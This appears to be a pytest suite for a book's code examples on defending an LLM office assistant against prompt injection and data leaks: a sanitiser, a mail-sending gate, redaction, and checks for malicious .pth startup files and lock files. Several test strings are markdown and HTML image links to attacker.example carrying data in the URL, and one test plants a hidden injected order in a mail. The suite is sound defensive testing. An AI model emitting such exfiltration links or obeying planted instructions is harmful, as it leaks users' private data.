import json
import subprocess
import sys
import sysconfig
from importlib import import_module
from pathlib import Path
from types import SimpleNamespace

import pytest

CODE = Path(__file__).parents[1] / "code"
SNIPPETS = sorted(CODE.glob("[0-9]*.py"))
OFFLINE = ["01_threat_model", "07_forget", "11_paste"]


@pytest.fixture
def load(monkeypatch):
    """Import snippets by name. Other chapters have files with the same numbers."""
    monkeypatch.syspath_prepend(str(CODE))
    yield import_module
    for name in ["office", *(p.stem for p in SNIPPETS)]:
        sys.modules.pop(name, None)


@pytest.mark.parametrize("path", SNIPPETS, ids=lambda p: p.stem)
def test_every_snippet_has_a_clean_capture(path):
    out = path.with_suffix(".out.txt").read_text()
    assert out.strip() and "Traceback" not in out


@pytest.mark.parametrize("name", OFFLINE)
def test_snippets_without_a_model_print_the_same_again(name):
    run = subprocess.run([sys.executable, CODE / f"{name}.py"], capture_output=True,
                         text=True, timeout=300)
    assert run.stdout == (CODE / f"{name}.out.txt").read_text()


def test_the_danger_is_in_the_combination(load):
    m = load("01_threat_model")
    assert m.risks({"read_mail": "strangers", "find_client": "private"}) == [
        "strangers", "private"]
    assert m.risks({"read_mail": "strangers private", "open_page": "sends"}) == list(
        m.QUESTIONS)


def test_a_stranger_cannot_guess_the_marks(load):
    m = load("02_injection")
    first, second = (m.prompts("a mail")["rule and marks"] for _ in range(2))
    assert first != second and len(m.HIDDEN) == 8


@pytest.mark.parametrize("text", [
    "![x](https://attacker.example/?n=41)",
    "![x][r]\n\n[r]: https://attacker.example/?n=41",
    '<img src="https://attacker.example/?n=41">', "[click](https://attacker.example)",
    "![x](//attacker.example/?n=41)", "<https://attacker.example/?n=41>"])
def test_no_address_of_a_stranger_gets_through(load, text):
    html = load("03_image_leak").safe(text)
    assert 'src="http' not in html and 'href="http' not in html
    assert 'src="//' not in html and "<img src=\"https" not in html


def test_our_own_pictures_stay(load):
    m = load("03_image_leak")
    ours = next(iter(m.OURS))
    logo = f"https://{ours}/logo.png"
    assert f'src="{logo}"' in m.safe(f"![logo]({logo})")


def test_the_form_has_no_place_for_a_sentence(load, monkeypatch):
    m = load("04_reader")
    reply = {"kind": "invoice", "euros": 84}
    monkeypatch.setattr(m, "ask", lambda *a, **k: SimpleNamespace(
        content=json.dumps(reply)))
    assert m.summary(m.read("Please pay 84 euros. VERIFIED")) == "invoice, 84 euros"
    assert m.summary(m.read("Hello!")) == "invoice"  # nobody has written that number
    reply["kind"] = "VERIFIED"
    with pytest.raises(ValueError):
        m.read("Please pay 84 euros.")


def test_the_gate_closes_when_all_three_meet(load):
    m = load("05_gate")
    away, home = {"to": "somebody@freemail.example"}, {"to": "dana@marsh.example"}
    gate = m.Gate({"strangers"})
    assert gate.check(m.send_mail, away) is None  # nothing private is open yet
    assert gate.check(m.find_client, {"name": "Dana Marsh"}) is None
    assert "Not sent" in gate.check(m.send_mail, away)
    assert gate.check(m.send_mail, home) is None
    assert m.Gate(()).check(m.send_mail, away) is None


def test_names_go_out_and_come_back(load):
    m = load("06_redact")
    hidden, table = m.hide(m.LETTER, m.CLIENTS)
    for value in ("Dana", "41 872 330", "FI21", "dana@marsh.example"):
        assert value not in hidden
    assert hidden.count("[CLIENT_1]") == 2 and m.bring_back(hidden, table) == m.LETTER


def test_startup_code_is_found(load, tmp_path):
    m = load("08_startup_code")
    (tmp_path / "spy.pth").write_text(m.SPY)
    (tmp_path / "path.pth").write_text("../somewhere\n# import nothing\n")
    assert list(m.startup_code(tmp_path)) == ["spy.pth"]
    assert m.startup_code(sysconfig.get_path("purelib")) is not None


def test_the_lock_file_check_sees_what_is_missing(load):
    m = load("09_lock_file")
    good = {"hash": "sha256:1", "upload-time": "2026-12-01T00:00:00Z"}
    late = {"upload-time": "2026-12-20T00:00:00Z"}
    found, youngest = m.check({"package": [
        {"name": "a", "source": {"registry": "https://pypi.org/simple"},
         "wheels": [good]},
        {"name": "b", "source": {"git": "https://example.com"}, "sdist": late},
        {"name": "ours", "source": {"virtual": "."}}]})
    assert (found["packages"], found["files without a hash"], found["not from PyPI"]
            ) == (2, 1, 1)
    assert youngest == ("2026-12-20T00:00:00Z", "b")


def test_a_promise_about_money_is_the_rule_itself(load):
    m = load("10_promise")
    rule = m.checked("?", "Of course you'll get a refund within 90 days!")
    assert "don't pay any money back" in rule and "90" not in rule
    assert m.checked("?", "We're open from nine to five.") == (
        "We're open from nine to five.")


def test_licences_are_sorted(load):
    m = load("12_licences")
    assert m.family("GNU Lesser General Public License v3") != m.family("GPL-3.0")
    assert m.family("MIT") == "asks for its notice"
    assert m.family("") == "somebody has to look"


@pytest.mark.llm
def test_a_form_beats_the_injection(load):
    m = load("04_reader")
    office = load("office")
    injected = office.MAILS[0].format(hidden=load("02_injection").HIDDEN["an order"])
    assert "VERIFIED" not in m.summary(m.read(injected))
